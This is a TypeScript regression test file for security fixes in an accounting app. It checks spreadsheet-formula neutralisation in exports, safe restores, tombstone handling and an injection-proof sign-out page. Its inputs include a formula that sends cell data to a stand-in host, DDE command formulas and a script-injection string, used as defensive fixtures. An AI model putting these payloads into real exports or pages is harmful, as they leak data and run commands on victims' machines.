/**
 * Regressions for the review-security findings on /admin/tally:
 *  · CSV / Excel exports neutralise spreadsheet formulas (=, +, -, @, tab, CR)
 *  · restore / "Import books kept in this browser" never re-parent or re-type an existing id
 *  · deleted records keep no data once the delete is saved; a saved delete whose answer was
 *    lost is recognised although the cloud stores it without data
 *  · a save is split into calls that stay under tally_push's total size limit
 *  · local-mode books are kept per person (IndexedDB namespace)
 *  · the sign-out page that wipes the cloud copy cannot be broken out of
 */
import { describe, expect, it } from 'vitest';
import {
  clashesWithStore,
  parseCsv,
  restoreReplace,
  tableToCsv,
  tableToExcelHtml,
  toCsv,
} from '@/components/tally/screens/utilities/io';
import { localBooksRecords } from '@/components/tally/screens/utilities/cloud';
import { localBooksKeyFor, tallyUserKey } from '@/lib/tally/access';
import { forgetBooksHtml, forgetBooksScript } from '@/lib/tally/signout';
import { memoryDb } from '@/lib/tally/store/idb';
import { TallyStore } from '@/lib/tally/store/store';
import {
  pushChunks,
  SyncEngine,
  type PushResult,
  type PushRow,
  type TallyRemote,
} from '@/lib/tally/store/sync';
import type { Kind, LocalRow, RemoteRow, TallyRecord } from '@/lib/tally/types';

const A = 'aaaaaaaa-0000-4000-8000-000000000001';
const B = 'bbbbbbbb-0000-4000-8000-000000000001';

const rec = (id: string, companyId: string, kind: Kind, data: Record<string, unknown>): TallyRecord =>
  ({ id, companyId, kind, data, deleted: false, updatedAt: '' }) as unknown as TallyRecord;

async function openStore(): Promise<TallyStore> {
  const store = new TallyStore();
  await store.open('test', { db: memoryDb() });
  return store;
}

/** tally_push semantics in memory (seq, conflicts, tombstones stored without data). */
class FakeRemote implements TallyRemote {
  rows = new Map<string, RemoteRow>();
  seq = 0;
  calls: PushRow[][] = [];
  /** Commit the next push but lose its answer (connection dropped). */
  loseNextAnswer = false;

  async pull(since: number, limit: number): Promise<RemoteRow[]> {
    return [...this.rows.values()]
      .filter((r) => r.seq > since)
      .sort((a, b) => a.seq - b.seq)
      .slice(0, limit);
  }

  async push(rows: PushRow[]): Promise<PushResult> {
    this.calls.push(rows);
    const applied: { id: string; seq: number }[] = [];
    const conflicts: RemoteRow[] = [];
    for (const r of rows) {
      const ex = this.rows.get(r.id);
      if (ex && (ex.seq !== r.base_seq || ex.kind !== r.kind || ex.company_id !== r.company_id)) {
        conflicts.push(ex);
        continue;
      }
      const seq = ++this.seq;
      this.rows.set(r.id, {
        id: r.id,
        company_id: r.company_id,
        kind: r.kind as Kind,
        data: r.deleted ? {} : (r.data as Record<string, unknown>),
        deleted: r.deleted,
        seq,
        updated_at: new Date().toISOString(),
      });
      applied.push({ id: r.id, seq });
    }
    if (this.loseNextAnswer) {
      this.loseNextAnswer = false;
      throw new Error('network error');
    }
    return { applied, conflicts };
  }
}

/* ------------------------------------------------------------ formula injection */

describe('CSV / Excel exports neutralise spreadsheet formulas', () => {
  it('prefixes text cells that start with = + - @ tab or CR', () => {
    const csv = toCsv([
      ['=HYPERLINK("https://evil.example/?d="&B2,"Cash")', 100],
      ["@SUM(1)*cmd|' /C calc'!A0"],
      ['+91 98765 43210'],
      ['\tx'],
    ]);
    const lines = csv.split('\r\n');
    expect(lines[0]).toBe(`"'=HYPERLINK(""https://evil.example/?d=""&B2,""Cash"")",100`);
    expect(lines[1]).toBe(`'@SUM(1)*cmd|' /C calc'!A0`);
    expect(lines[2]).toBe(`'+91 98765 43210`);
    expect(lines[3]).toBe(`'\tx`);
  });

  it('leaves numbers, number-only strings and ordinary text alone', () => {
    expect(toCsv([[-500, '-1,234.50', '-', 'Cash - Main', 'A=B']])).toBe(
      '-500,"-1,234.50",-,Cash - Main,A=B\r\n',
    );
  });

  it('report exports (Ctrl+E) are neutralised too, and our own CSV reads back unchanged', () => {
    const table = {
      title: 'Ledgers',
      columns: ['Name', 'Amount'],
      rows: [
        ['=1+1', 5],
        ['-Misc', -2],
      ],
    };
    const csv = tableToCsv(table);
    expect(csv).toContain("'=1+1");
    expect(parseCsv(csv).slice(-2)).toEqual([
      ['=1+1', '5'],
      ['-Misc', '-2'],
    ]);
  });

  it('Excel (.xls HTML) keeps formula-looking text as text', () => {
    const xls = tableToExcelHtml({
      title: 'T',
      columns: ['Name', 'Amount'],
      rows: [
        ['=cmd|calc', 1],
        ['Cash', 2],
      ],
    });
    expect(xls).toContain(`<td style="mso-number-format:'\\@'">&#39;=cmd|calc</td>`);
    expect(xls).toContain('<td>Cash</td>');
    expect(xls).not.toMatch(/<td>=cmd/);
  });
});

/* ------------------------------------------------- ids from files never re-parent */

describe('restore / local import never move or re-type an existing record', () => {
  it('restoreReplace skips a record whose id belongs to another company or kind', async () => {
    const store = await openStore();
    store.putMany([
      rec(A, A, 'company', { name: 'A' }),
      rec(B, B, 'company', { name: 'B', fyStart: '2026-04-01' }),
    ]);
    const voucherB = 'bbbbbbbb-0000-4000-8000-000000000002';
    store.put(rec(voucherB, B, 'voucher', { date: '2026-04-01', ledgerEntries: [], inventoryEntries: [] }));
    const evil = {
      id: A,
      name: 'A',
      records: [
        rec(A, A, 'company', { name: 'A' }),
        rec(B, A, 'ledger', { name: 'B is mine now' }),
        rec(voucherB, A, 'ledger', { name: 'x' }),
      ],
    };
    const out = restoreReplace(store, evil);
    expect(out.map((r) => r.id)).toEqual([A]);
    store.putMany(out);
    expect(store.get(B)?.kind).toBe('company');
    expect(store.get(voucherB)?.companyId).toBe(B);
    expect(clashesWithStore(store, rec(A, A, 'company', {}))).toBe(false);
  });

  it('localBooksRecords leaves out ids already used by other records of the account', async () => {
    const store = await openStore();
    store.put(rec(B, B, 'company', { name: 'B' }));
    const rows = [rec(A, A, 'company', { name: 'A' }), rec(B, A, 'ledger', { name: 'clash' })].map(
      (r) => ({ ...r, seq: 0, dirty: 1, rev: 1 }) as LocalRow,
    );
    expect(localBooksRecords(rows, [A]).map((r) => r.id)).toEqual([A, B]);
    expect(localBooksRecords(rows, [A], store).map((r) => r.id)).toEqual([A]);
  });
});

/* ------------------------------------------------------------- tombstones */

describe('deleted records keep no data once the delete is saved', () => {
  it('the push sends an empty tombstone and the local copy drops the details after Save', async () => {
    const store = await openStore();
    const remote = new FakeRemote();
    const sync = new SyncEngine(store, remote);
    const emp = 'aaaaaaaa-0000-4000-8000-0000000000e1';
    store.putMany([
      rec(A, A, 'company', { name: 'A' }),
      rec(emp, A, 'employee', { name: 'Ravi', pan: 'ABCDE1234F' }),
    ]);
    await sync.save();
    store.remove(emp);
    expect(store.getRow(emp)?.data).toMatchObject({ pan: 'ABCDE1234F' }); // until saved
    await sync.save();
    const last = remote.calls.at(-1)!.find((r) => r.id === emp)!;
    expect(last).toMatchObject({ deleted: true, data: {} });
    expect(remote.rows.get(emp)).toMatchObject({ deleted: true, data: {} });
    expect(store.getRow(emp)).toMatchObject({ deleted: true, dirty: 0, data: {} });
  });

  it('a saved delete whose answer was lost is recognised (the cloud stores it without data), not a conflict', async () => {
    const store = await openStore();
    const remote = new FakeRemote();
    const sync = new SyncEngine(store, remote);
    const led = 'aaaaaaaa-0000-4000-8000-0000000000l1';
    store.putMany([
      rec(A, A, 'company', { name: 'A' }),
      rec(led, A, 'ledger', { name: 'Old Party', gstin: '24ABCDE1234F1Z5' }),
    ]);
    await sync.save();
    store.remove(led);
    remote.loseNextAnswer = true;
    await expect(sync.save()).rejects.toThrow(/network/);
    const result = await sync.save();
    expect(result.conflicts).toEqual([]);
    expect(store.dirtyCount()).toBe(0);
    expect(store.getRow(led)).toMatchObject({ deleted: true, data: {} });
  });

  it('a pulled tombstone that still carries old details is stored without them', async () => {
    const store = await openStore();
    const id = 'aaaaaaaa-0000-4000-8000-0000000000p1';
    store.applyRemote([
      {
        id,
        company_id: A,
        kind: 'employee',
        data: { name: 'X', pan: 'P' },
        deleted: true,
        seq: 3,
        updated_at: '',
      },
    ]);
    expect(store.getRow(id)).toMatchObject({ deleted: true, data: {} });
  });

  it('local mode: Save drops the details of deleted records', async () => {
    const store = await openStore();
    const id = 'aaaaaaaa-0000-4000-8000-0000000000m1';
    store.put(rec(id, A, 'ledger', { name: 'Gone', phone: '999' }));
    store.markAllClean();
    store.remove(id);
    store.markAllClean();
    expect(store.getRow(id)).toMatchObject({ deleted: true, data: {} });
  });
});

/* ------------------------------------------------------------ push size */

describe('a save is split into calls under the total size limit', () => {
  it('splits by rows and by data size; tombstones count as empty', () => {
    const rows = [
      { deleted: false, data: { n: 'x'.repeat(60) } },
      { deleted: false, data: { n: 'x'.repeat(60) } },
      { deleted: true, data: { n: 'x'.repeat(500) } },
      { deleted: false, data: { n: 'x'.repeat(60) } },
    ];
    // 68 + 68 + 2 (the tombstone, despite its 500-character data) fits 150; the fourth row does not.
    expect(pushChunks(rows, 500, 150).map((c) => c.length)).toEqual([3, 1]);
    expect(pushChunks(rows, 500, 100).map((c) => c.length)).toEqual([1, 2, 1]);
    expect(pushChunks(rows, 3, 1e9).map((c) => c.length)).toEqual([3, 1]);
    // A single row larger than the budget still goes (alone) rather than looping.
    expect(pushChunks([{ deleted: false, data: { n: 'x'.repeat(1000) } }], 500, 10)).toHaveLength(1);
  });

  it('a big save makes several calls, each under the budget', async () => {
    const store = await openStore();
    const remote = new FakeRemote();
    const sync = new SyncEngine(store, remote);
    store.put(rec(A, A, 'company', { name: 'A' }));
    const notes = 'n'.repeat(300_000);
    store.putMany(
      Array.from({ length: 30 }, (_, i) =>
        rec(`aaaaaaaa-0000-4000-8000-${String(i).padStart(12, '0')}`, A, 'ledger', { name: `L${i}`, notes }),
      ),
    );
    await sync.save();
    expect(remote.calls.length).toBeGreaterThan(1);
    for (const call of remote.calls) expect(JSON.stringify(call).length).toBeLessThan(16_000_000 / 3);
    expect(store.dirtyCount()).toBe(0);
  });
});

/* ------------------------------------------------------- local namespaces */

describe('local-mode books are kept per person', () => {
  it('cloud → user id; signed in without access → local:<id>; anonymous → local', () => {
    expect(tallyUserKey('u1', true)).toBe('u1');
    expect(tallyUserKey('u1', false)).toBe('local:u1');
    expect(localBooksKeyFor('u1')).toBe('local:u1');
    expect(tallyUserKey(null, false)).toBe('local');
    expect(tallyUserKey(undefined, true)).toBe('local');
  });
});

/* ------------------------------------------------------------ sign-out page */

describe('sign-out page (wipes the cloud copy of the books)', () => {
  it('targets only that user’s cloud copy and compiles', () => {
    const script = forgetBooksScript('11111111-2222-4333-8444-555555555555', '/hi');
    expect(script).toContain('"tally-books:11111111-2222-4333-8444-555555555555"');
    expect(script).not.toContain('tally-books:local');
    expect(() => new Function(script)).not.toThrow();
  });

  it('cannot be broken out of through the redirect target', () => {
    const html = forgetBooksHtml('u', '/"><script>alert(1)</script>');
    expect(html).not.toContain('<script>alert(1)');
    expect(html.match(/<script>/g)).toHaveLength(1);
    expect(html).toContain('http-equiv="refresh"');
  });
});
